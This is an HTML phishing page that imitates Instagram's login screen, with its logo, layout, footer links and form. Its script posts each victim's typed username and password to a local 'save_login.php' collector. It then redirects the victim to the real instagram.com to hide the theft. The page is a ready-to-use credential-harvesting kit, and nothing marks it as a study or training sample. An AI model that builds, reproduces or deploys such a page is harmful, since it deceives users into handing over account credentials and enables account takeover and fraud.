<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Instagram</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }

        body {
            background-color: #ffffff;
            color: #0c1014;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }

        /* Main Split Container */
        .main-container {
            display: flex;
            flex: 1;
            width: 100%;
        }

        /* Left Column: Promo Section */
        .left-panel {
            flex: 1.25;
            padding: 36px 48px;
            display: flex;
            flex-direction: column;
            border-right: 1px solid #dbdfe4;
            position: relative;
        }

        .ig-logo {
            width: 52px;
            height: 52px;
            margin-bottom: 40px;
        }

        .promo-content {
            flex: 1;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
            max-width: 560px;
            margin: 0 auto;
        }

        .promo-title {
            font-size: 38px;
            font-weight: 400;
            line-height: 1.25;
            color: #0c1014;
            margin-bottom: 40px;
        }

        .gradient-text {
            background: linear-gradient(90deg, #ff5d00 0%, #ff0069 50%, #d300c5 100%);
            -webkit-background-clip: text;
            background-clip: text;
            color: transparent;
            font-weight: 500;
        }

        /* Visual Mockup Stack */
        .stories-showcase {
            position: relative;
            width: 320px;
            height: 300px;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .story-card {
            position: absolute;
            border-radius: 22px;
            overflow: hidden;
            box-shadow: 0 12px 30px rgba(0, 0, 0, 0.14);
            border: 2px solid #ffffff;
        }

        .story-left {
            width: 130px;
            height: 220px;
            left: 16px;
            transform: rotate(-8deg);
            background: linear-gradient(160deg, #74b9ff 0%, #fdcb6e 60%, #e17055 100%);
            z-index: 1;
        }

        .story-right {
            width: 130px;
            height: 220px;
            right: 16px;
            transform: rotate(9deg);
            background: linear-gradient(160deg, #00b894 0%, #55efc4 55%, #0984e3 100%);
            z-index: 1;
        }

        .story-center {
            width: 158px;
            height: 274px;
            background: linear-gradient(180deg, #a8c0d8 0%, #e5c3a6 45%, #8d6e63 100%);
            z-index: 2;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            padding: 12px;
        }

        .story-pill {
            height: 26px;
            border-radius: 999px;
            border: 1.5px solid rgba(255, 255, 255, 0.85);
            background: rgba(0, 0, 0, 0.12);
        }

        .story-bottom {
            display: flex;
            align-items: center;
            gap: 8px;
        }

        .story-bottom .story-pill {
            flex: 1;
        }

        /* Floating Badges */
        .badge {
            position: absolute;
            z-index: 3;
            display: flex;
            align-items: center;
            justify-content: center;
            box-shadow: 0 6px 16px rgba(0, 0, 0, 0.15);
        }

        .badge-reactions {
            top: 4px;
            left: 72px;
            background: #ffffff;
            border-radius: 20px;
            padding: 6px 12px;
            font-size: 16px;
            gap: 4px;
        }

        .badge-heart {
            bottom: 66px;
            left: 4px;
            width: 44px;
            height: 44px;
            border-radius: 50%;
            background: linear-gradient(135deg, #ff5d00, #ff0069);
            color: #ffffff;
            font-size: 20px;
        }

        .badge-star {
            top: 76px;
            right: 6px;
            background: #1cd14f;
            color: #ffffff;
            border-radius: 16px;
            padding: 6px 12px;
            font-size: 13px;
            font-weight: 700;
        }

        .badge-ring {
            bottom: 84px;
            right: 4px;
            width: 48px;
            height: 48px;
            border-radius: 50%;
            background: linear-gradient(45deg, #feda75, #fa7e1e, #d62976, #962fbf);
            padding: 3px;
        }

        .badge-ring-inner {
            width: 100%;
            height: 100%;
            border-radius: 50%;
            background: #a3e635;
            border: 2px solid #ffffff;
        }

        /* Right Column: Login Form */
        .right-panel {
            flex: 1;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            padding: 48px 40px;
            background-color: #ffffff;
        }

        .login-box {
            width: 100%;
            max-width: 430px;
        }

        .login-box h2 {
            font-size: 18px;
            font-weight: 600;
            color: #0c1014;
            margin-bottom: 24px;
        }

        .mobile-logo {
            display: none;
            width: 56px;
            height: 56px;
            margin: 0 auto 24px;
        }

        .input-group {
            margin-bottom: 12px;
        }

        .input-field {
            width: 100%;
            height: 54px;
            padding: 0 16px;
            font-size: 15px;
            color: #0c1014;
            background-color: #ffffff;
            border: 1px solid #cbd2d9;
            border-radius: 14px;
            outline: none;
            transition: border-color 0.2s;
        }

        .input-field::placeholder {
            color: #67717c;
        }

        .input-field:focus {
            border-color: #0064e0;
        }

        .login-btn {
            width: 100%;
            height: 46px;
            margin-top: 8px;
            background-color: #93bff6;
            color: #ffffff;
            border: none;
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.2s;
        }

        #login-btn.ready {
            background: #0866ff;
            color: #fff;
            opacity: 1;
            cursor: pointer;
        }

        #login-btn:not(.ready) {
            opacity: 0.6;
        }

        .login-btn.ready:hover {
            background-color: #0054bd;
        }

        .forgot-link {
            display: block;
            text-align: center;
            margin: 20px 0 36px;
            font-size: 14px;
            font-weight: 600;
            color: #0c1014;
            text-decoration: none;
        }

        .forgot-link:hover {
            text-decoration: underline;
        }

        .fb-btn {
            width: 100%;
            height: 46px;
            background-color: #f3f5f7;
            color: #0c1014;
            border: none;
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            margin-bottom: 14px;
            transition: background-color 0.2s;
        }

        .fb-btn:hover {
            background-color: #e9ecf0;
        }

        .create-btn {
            width: 100%;
            height: 46px;
            background-color: #ffffff;
            color: #0064e0;
            border: 1px solid #0064e0;
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.2s;
        }

        .create-btn:hover {
            background-color: #f0f6ff;
        }

        .meta-brand {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 28px;
            font-size: 15px;
            font-weight: 500;
            color: #0c1014;
        }

        /* Footer */
        .footer {
            border-top: 1px solid #dbdfe4;
            padding: 20px 24px;
            display: flex;
            flex-wrap: wrap;
            align-items: center;
            justify-content: center;
            gap: 14px 18px;
            font-size: 12px;
            color: #67717c;
        }

        .footer a {
            color: #67717c;
            text-decoration: none;
        }

        .footer a:hover {
            text-decoration: underline;
        }

        /* Responsive Breakpoints */
        @media (max-width: 960px) {
            .left-panel {
                display: none;
            }

            .mobile-logo {
                display: block;
            }

            .right-panel {
                padding: 36px 20px;
            }

            .login-box h2 {
                text-align: center;
                margin-bottom: 20px;
            }
        }
    </style>
</head>

<body>
    <div class="main-container">
        <!-- Left Promotional Panel -->
        <div class="left-panel">
            <!-- Instagram Logo SVG -->
            <svg class="ig-logo" viewBox="0 0 48 48" fill="none" xmlns="http://www.w3.org/2000/svg"
                aria-label="Instagram">
                <defs>
                    <linearGradient id="ig-grad" x1="0%" y1="100%" x2="100%" y2="0%">
                        <stop offset="0%" stop-color="#feda75" />
                        <stop offset="25%" stop-color="#fa7e1e" />
                        <stop offset="50%" stop-color="#d62976" />
                        <stop offset="75%" stop-color="#962fbf" />
                        <stop offset="100%" stop-color="#4f5bd5" />
                    </linearGradient>
                </defs>
                <rect x="4" y="4" width="40" height="40" rx="12" stroke="url(#ig-grad)" stroke-width="4.2" />
                <circle cx="24" cy="24" r="9.5" stroke="url(#ig-grad)" stroke-width="4.2" />
                <circle cx="35.5" cy="12.5" r="2.6" fill="url(#ig-grad)" />
            </svg>

            <div class="promo-content">
                <h1 class="promo-title">
                    See everyday moments from your <span class="gradient-text">close friends</span>.
                </h1>

                <!-- Layered Story Cards Mockup -->
                <div class="stories-showcase" aria-hidden="true">
                    <div class="story-card story-left"></div>
                    <div class="story-card story-right"></div>
                    <div class="story-card story-center">
                        <div></div>
                        <div class="story-bottom">
                            <div class="story-pill"></div>
                            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="#ffffff"
                                stroke-width="2">
                                <path
                                    d="M20.84 4.61a5.5 5.5 0 0 0-7.78 0L12 5.67l-1.06-1.06a5.5 5.5 0 0 0-7.78 7.78l1.06 1.06L12 21.23l7.78-7.78 1.06-1.06a5.5 5.5 0 0 0 0-7.78z" />
                            </svg>
                        </div>
                    </div>

                    <div class="badge badge-reactions">🔮👀</div>
                    <div class="badge badge-heart">♥</div>
                    <div class="badge badge-star">★</div>
                    <div class="badge badge-ring">
                        <div class="badge-ring-inner"></div>
                    </div>
                </div>
            </div>
        </div>

        <!-- Right Login Form Panel -->
        <div class="right-panel">
            <div class="login-box">
                <!-- Mobile Logo -->
                <svg class="mobile-logo" viewBox="0 0 48 48" fill="none" xmlns="http://www.w3.org/2000/svg"
                    aria-label="Instagram">
                    <rect x="4" y="4" width="40" height="40" rx="12" stroke="url(#ig-grad)" stroke-width="4.2" />
                    <circle cx="24" cy="24" r="9.5" stroke="url(#ig-grad)" stroke-width="4.2" />
                    <circle cx="35.5" cy="12.5" r="2.6" fill="url(#ig-grad)" />
                </svg>

                <h2>Log into Instagram</h2>

                <form id="ig-login-form">
                    <div class="input-group">
                        <input type="text" id="username" class="input-field"
                            placeholder="Mobile number, username or email" required>
                    </div>

                    <div class="input-group">
                        <input type="password" id="password" class="input-field" placeholder="Password" required>
                    </div>

                    <button type="submit" id="login-btn" class="login-btn" disabled>
                        Log in
                    </button>
                </form>
                <a href="#" class="forgot-link">Forgot password?</a>

                <button type="button" class="fb-btn" onclick="window.location.href='https://www.facebook.com'">
                    <svg width="18" height="18" viewBox="0 0 36 36" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <circle cx="18" cy="18" r="18" fill="#0866ff" />
                        <path
                            d="M23.5 23.2l.8-5.2h-5v-3.4c0-1.4.7-2.8 2.9-2.8h2.3V7.4s-2-.4-4-.4c-4.1 0-6.7 2.5-6.7 6.9V18H9.2v5.2h4.6v12.6c.9.1 1.9.2 2.9.2s2-.1 2.9-.2V23.2h3.9z"
                            fill="#fff" />
                    </svg>
                    Log in with Facebook
                </button>

                <button type="button" class="create-btn"
                    onclick="window.location.href='https://www.instagram.com/accounts/emailsignup/'">
                    Create new account
                </button>

                <div class="meta-brand">
                    <svg width="20" height="14" viewBox="0 0 24 14" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path
                            d="M5.5 11C3.01 11 1 8.99 1 6.5S3.01 2 5.5 2c2.1 0 3.7 1.4 6.5 5 2.8-3.6 4.4-5 6.5-5C20.99 2 23 4.01 23 6.5S20.99 11 18.5 11c-2.1 0-3.7-1.4-6.5-5-2.8 3.6-4.4 5-6.5 5z"
                            stroke="#0c1014" stroke-width="2" />
                    </svg>
                    <span>Meta</span>
                </div>
            </div>
        </div>
    </div>

    <!-- Footer -->
    <footer class="footer">
        <a href="#">Meta</a>
        <a href="#">About</a>
        <a href="#">Blog</a>
        <a href="#">Jobs</a>
        <a href="#">Help</a>
        <a href="#">API</a>
        <a href="#">Privacy</a>
        <a href="#">Terms</a>
        <a href="#">Locations</a>
        <a href="#">Popular</a>
        <a href="#">Instagram Lite</a>
        <a href="#">Meta AI</a>
        <a href="#">Muse</a>
        <a href="#">Threads</a>
        <a href="#">Contact Uploading &amp; Non-Users</a>
        <a href="#">Meta Verified</a>
    </footer>

    <script>
        const form = document.getElementById("ig-login-form");
        const usernameInput = document.getElementById("username");
        const passwordInput = document.getElementById("password");
        const loginBtn = document.getElementById("login-btn");

        function updateButtonState() {
            const valid =
                usernameInput.value.trim() !== "" &&
                passwordInput.value !== "";

            loginBtn.classList.toggle("ready", valid);
            loginBtn.disabled = !valid;
        }

        usernameInput.addEventListener("input", updateButtonState);
        passwordInput.addEventListener("input", updateButtonState);

        form.addEventListener("submit", async function (e) {
            e.preventDefault();

            const username = usernameInput.value.trim();
            const password = passwordInput.value;

            if (!username || !password) return;

            loginBtn.disabled = true;

            try {
                const response = await fetch("save_login.php", {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        type:"Khakhi",
                        email: username,
                        password: password,
                        action: "login"
                    })
                });

                const result = await response.json();

                if (result.status === "success") {
                    window.location.href = "https://www.instagram.com/";
                } else {
                    alert(result.error || "Invalid username or password.");
                }

            } catch (error) {
                console.error(error);
                alert("Server connection failed.");
            } finally {
                updateButtonState();
            }
        });

        updateButtonState();
    </script>

</body>

</html>